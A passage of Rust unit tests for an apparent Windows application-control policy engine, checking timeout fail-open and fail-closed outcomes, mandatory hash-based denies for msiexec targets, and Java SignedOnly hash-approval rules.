        mixed_cmd.cmd.block_interactive_for_non_admins = true;
        mixed_cmd.types.insert(
            ScriptTypeId::parse(ScriptTypeId::BATCH).unwrap(),
            palisade_policy::scripts::ScriptTypePolicy {
                mode: palisade_policy::scripts::ScriptTypeMode::Audit,
                ..Default::default()
            },
        );
        mixed_cmd.types.insert(
            ScriptTypeId::parse(ScriptTypeId::COMMAND).unwrap(),
            palisade_policy::scripts::ScriptTypePolicy {
                mode: palisade_policy::scripts::ScriptTypeMode::Enforce,
                ..Default::default()
            },
        );
        let slow_bridge = ScriptFactsBridge::builtin()
            .with_timeout(TimeoutPolicy::new(250, TimeoutAction::FailClosed));
        let slow_refresh = || {
            std::thread::sleep(std::time::Duration::from_millis(270));
            None
        };
        let bare_cmd = ScriptInvocation {
            pid: 730,
            image_path: r"C:\Windows\System32\cmd.exe".to_owned(),
            command_line: "cmd.exe".to_owned(),
            is_admin: false,
            ..Default::default()
        };
        let cmd_timeout = slow_bridge.evaluate(
            &bare_cmd,
            &BTreeMap::new(),
            &mixed_cmd,
            &empty_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([12; 16]),
            Some(&slow_refresh),
        );
        assert_eq!(cmd_timeout.outcome, ScriptDecisionOutcome::TimeoutBlocked);

        // 2a. End-to-end initial mandatory deny followed by timeout under FailOpen:
        //     target 1 (`bad.msi`) matches a mandatory deny rule, then the budget expires
        //     before target 2 (`second.mst`) starts -> FailOpen MUST preserve `Blocked`.
        let bad_msi_sha = "1".repeat(64);
        let second_mst_sha = "2".repeat(64);
        let mand_rs_id = RuleSetId::from(test_uuid(40));
        let mand_rule = Rule {
            id: RuleId::from(test_uuid(41)),
            display_id: None,
            name: "Mandatory block bad.msi".to_owned(),
            description: None,
            enabled: true,
            activates_at: None,
            expires_at: None,
            on_expire: OnExpire::default(),
            object_types: Vec::new(),
            match_: Match::Criterion(Criterion::new(
                Field::HashSha256,
                Operator::Equals,
                [bad_msi_sha.clone()],
            )),
            catch_all: false,
            attribute: false,
            action: Action::Deny(palisade_policy::model::DenyOptions::default()),
            effects: Effects::default(),
            order: None,
            priority: None,
            enforcement_override: EnforcementOverride::Inherit,
            scope: None,
            metadata: RuleMetadata::default(),
        };
        let mut mand_doc = empty_pol.document().clone();
        mand_doc.policy.rule_sets.push(mand_rs_id);
        mand_doc.rule_sets.push(RuleSet {
            id: mand_rs_id,
            name: "Mandatory Deny".to_owned(),
            description: None,
            version: None,
            kind: RuleSetKind::Blocklist,
            mandatory: true,
            os: Os::Windows,
            read_only: false,
            hidden: false,
            mode_override: None,
            allow_child_suppress: None,
            category_path: None,
            band: 0,
            rules: vec![mand_rule],
            metadata: Metadata::default(),
        });
        let mand_pol = mand_doc.validate().unwrap();
        let mand_eval = Evaluator::new(&mand_pol).unwrap();
        let fail_open_bridge = ScriptFactsBridge::builtin()
            .with_timeout(TimeoutPolicy::new(250, TimeoutAction::FailOpen));
        let msi_two_targets = ScriptInvocation {
            pid: 731,
            image_path: r"C:\Windows\System32\msiexec.exe".to_owned(),
            command_line: r"msiexec.exe /i C:\Apps\bad.msi TRANSFORMS=C:\Apps\second.mst"
                .to_owned(),
            is_admin: true,
            ..Default::default()
        };
        let mut msi_ids = BTreeMap::new();
        msi_ids.insert(
            r"C:\Apps\bad.msi".to_owned(),
            TargetIdentityOverride {
                sha256: Some(bad_msi_sha),
                ..Default::default()
            },
        );
        msi_ids.insert(
            r"C:\Apps\second.mst".to_owned(),
            TargetIdentityOverride {
                sha256: Some(second_mst_sha.clone()),
                ..Default::default()
            },
        );
        let enforce_settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };
        // Expiry sequence: check #1 (pre-evaluate_targets) = false, check #2 (before target 1) = false,
        // check #3 (after target 1 completes!) = true -> target 1 mandatory Blocked, target 2 never runs.
        let mut checks_mand = 0usize;
        let mand_timeout_dec = fail_open_bridge.evaluate_with_expiry(
            &msi_two_targets,
            &msi_ids,
            &enforce_settings,
            &mand_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([120; 16]),
            None,
            &mut || {
                checks_mand += 1;
                checks_mand >= 3
            },
        );
        assert_eq!(
            mand_timeout_dec.outcome,
            ScriptDecisionOutcome::Blocked,
            "completed mandatory deny must survive FailOpen timeout on later target"
        );
        assert_eq!(mand_timeout_dec.target_verdicts.len(), 1);
        assert!(mand_timeout_dec.target_verdicts[0].is_mandatory_deny);

        // 2b. End-to-end second-look timeout under FailOpen:
        //     Initial pass evaluates target 1 (`good.msi` -> Allowed) and target 2 (`bad.mst` -> Blocked).
        //     Second-look refresh returns `fresh_eval` (still allowing `good.msi`, blocking `bad.mst`),
        //     and the budget expires after re-evaluating target 1 BEFORE target 2 is re-evaluated.
        //     FailOpen MUST preserve the un-refreshed initial `Blocked` verdict on target 2!
        let good_msi_sha = "3".repeat(64);
        let stale_pol = policy_allowing_sha(&good_msi_sha);
        let stale_eval = Evaluator::new(&stale_pol).unwrap();
        let fresh_pol = policy_allowing_sha(&good_msi_sha);
        let fresh_eval = Evaluator::new(&fresh_pol).unwrap();
        let msi_second_look = ScriptInvocation {
            pid: 731,
            image_path: r"C:\Windows\System32\msiexec.exe".to_owned(),
            command_line: r"msiexec.exe /i C:\Apps\good.msi TRANSFORMS=C:\Apps\bad.mst".to_owned(),
            is_admin: true,
            ..Default::default()
        };
        let mut sl_ids = BTreeMap::new();
        sl_ids.insert(
            r"C:\Apps\good.msi".to_owned(),
            TargetIdentityOverride {
                sha256: Some(good_msi_sha),
                ..Default::default()
            },
        );
        sl_ids.insert(
            r"C:\Apps\bad.mst".to_owned(),
            TargetIdentityOverride {
                sha256: Some(second_mst_sha),
                ..Default::default()
            },
        );
        let refresh_ok = || Some(&fresh_eval);
        // Expiry checks:
        // 1: pre-initial evaluate_targets (false)
        // 2..=5: initial target 1 before/after + target 2 before/after (false)
        // 6: post-refresh_fn (false)
        // 7: refreshed target 1 before (false)
        // 8: refreshed target 1 after -> true! (target 2 never re-evaluated!)
        let mut checks_sl = 0usize;
        let sl_timeout_dec = fail_open_bridge.evaluate_with_expiry(
            &msi_second_look,
            &sl_ids,
            &enforce_settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([121; 16]),
            Some(&refresh_ok),
            &mut || {
                checks_sl += 1;
                checks_sl >= 8
            },
        );
        assert!(sl_timeout_dec.second_look_performed);
        assert_eq!(
            sl_timeout_dec.outcome,
            ScriptDecisionOutcome::Blocked,
            "second-look timeout under FailOpen must preserve un-refreshed initial Blocked verdict"
        );

        // 3. Final-target deadline check: evaluate_targets returns `timed_out == true` when
        //    deadline has already elapsed after evaluating the final target.
        let zero_targets = vec![ScriptTarget {
            kind: TargetKind::File,
            raw: r"C:\Temp\a.vbs".to_owned(),
            path: Some(r"C:\Temp\a.vbs".to_owned()),
            resolved_path: Some(r"C:\Temp\a.vbs".to_owned()),
            script_type: ScriptTypeId::VBSCRIPT.to_owned(),
            is_remote: false,
            is_ads: false,
            engine_override: None,
            action_hint: None,
            content_hash: None,
            normalised_hash: None,
            jar_report: None,
            python_stub_report: None,
            wsf_external_refs: Vec::new(),
        }];
        let mut post_target_calls = 0usize;
        let res_post_deadline = evaluate_targets(
            &zero_targets,
            &BTreeMap::new(),
            &enforce_settings,
            &empty_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &EvaluationContext::new(),
            &enforce_state,
            TraceId([13; 16]),
            &mut || {
                post_target_calls += 1;
                post_target_calls >= 2
            },
        );
        assert_eq!(res_post_deadline.verdicts.len(), 1);
        assert!(res_post_deadline.timed_out);

        // 4. SignedOnly uses authoritative inspected JAR digest (identity.sha256) rather than
        //    fallback target_bytes hash, so approving fallback hash A does not clear guard for B.
        let fallback_bytes = b"PK\x03\x04fallback-A".to_vec();
        let sha_a = {
            let d = Sha256::digest(&fallback_bytes);
            d.iter().map(|b| format!("{b:02x}")).collect::<String>()
        };
        let sha_b = "b".repeat(64);
        let pol_a = policy_allowing_sha(&sha_a);
        let eval_a = Evaluator::new(&pol_a).unwrap();
        let mut java_settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };
        java_settings.java.mode = JavaMode::SignedOnly;
        let mut jar_inv = ScriptInvocation {
            pid: 732,
            image_path: r"C:\Java\bin\java.exe".to_owned(),
            command_line: r"java.exe -jar C:\Apps\mismatch.jar".to_owned(),
            ..Default::default()
        };
        jar_inv
            .target_bytes
            .insert(r"C:\Apps\mismatch.jar".to_owned(), fallback_bytes);
        let mut ids = BTreeMap::new();
        ids.insert(
            r"C:\Apps\mismatch.jar".to_owned(),
            TargetIdentityOverride {
                sha256: Some(sha_b.clone()),
                ..Default::default()
            },
        );
        let bridge = ScriptFactsBridge::builtin();
        let mismatch_dec = bridge.evaluate(
            &jar_inv,
            &ids,
            &java_settings,
            &eval_a,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([14; 16]),
            None,
        );
        assert_eq!(mismatch_dec.outcome, ScriptDecisionOutcome::Blocked);
        assert!(
            mismatch_dec
                .guard_findings
                .iter()
                .any(|g| g.guard_id == "java.unsigned_or_invalid_jar"),
            "approving fallback hash A must not clear SignedOnly guard for inspected hash B"
        );

        // 5. Multi-digest exact SHA-256 rule listing BOTH jar digest AND its flipped-first-nibble
        //    digest still satisfies SignedOnly, while a negated hash rule is rejected.
        let mut flipped_b = String::with_capacity(64);
        flipped_b.push('0');
        flipped_b.push_str(&sha_b[1..]);
        let mut multi_doc = pol_a.document().clone();
        multi_doc.rule_sets[0].rules[0].match_ = Match::Criterion(Criterion::new(
            Field::HashSha256,
            Operator::Equals,
            [sha_b.clone(), flipped_b],
        ));
        let multi_pol = multi_doc.validate().unwrap();
        let multi_eval = Evaluator::new(&multi_pol).unwrap();
        let multi_dec = bridge.evaluate(
            &jar_inv,
            &ids,
            &java_settings,
            &multi_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([15; 16]),
            None,
        );
        assert_eq!(
            multi_dec.outcome,
            ScriptDecisionOutcome::Allowed,
            "multi-digest positive SHA-256 allow rule must satisfy SignedOnly"
        );

        // A path-only allow rule must NOT satisfy SignedOnly (no explicit SHA-256 approval).
        let mut path_doc = pol_a.document().clone();
        path_doc.rule_sets[0].rules[0].match_ = Match::Criterion(Criterion::new(
            Field::PathFull,
            Operator::Equals,
            [r"C:\Apps\mismatch.jar".to_owned()],
        ));
        let path_pol = path_doc.validate().unwrap();
        let path_eval = Evaluator::new(&path_pol).unwrap();
        let path_dec = bridge.evaluate(
            &jar_inv,
            &ids,
            &java_settings,
            &path_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([16; 16]),
            None,
        );
        assert_eq!(
            path_dec.outcome,
            ScriptDecisionOutcome::Blocked,
            "path-only allow rule must NOT satisfy SignedOnly explicit hash approval"
        );

        // A catch-all allow rule (matches empty facts) must NOT satisfy SignedOnly either.
        let mut catchall_doc = pol_a.document().clone();
        catchall_doc.policy.precedence_model = PrecedenceModel::FirstMatch;
        catchall_doc.rule_sets[0].rules[0].name = "Default allow catch-all".to_owned();
        catchall_doc.rule_sets[0].rules[0].order = Some(999_990);
        catchall_doc.rule_sets[0].rules[0].match_ = Match::All(Vec::new());
        catchall_doc.rule_sets[0].rules[0].catch_all = true;
        catchall_doc.policy.confirm_permit_all =
            Some(palisade_policy::model::CONFIRM_PERMIT_ALL.to_owned());
        let catchall_pol = catchall_doc.validate().unwrap();
        let catchall_eval = Evaluator::new(&catchall_pol).unwrap();
        let catchall_dec = bridge.evaluate(
            &jar_inv,
            &ids,
            &java_settings,
            &catchall_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([17; 16]),
            None,
        );
        assert_eq!(
            catchall_dec.outcome,
            ScriptDecisionOutcome::Blocked,
            "catch-all allow rule must NOT satisfy SignedOnly explicit hash approval"
        );
    }
}
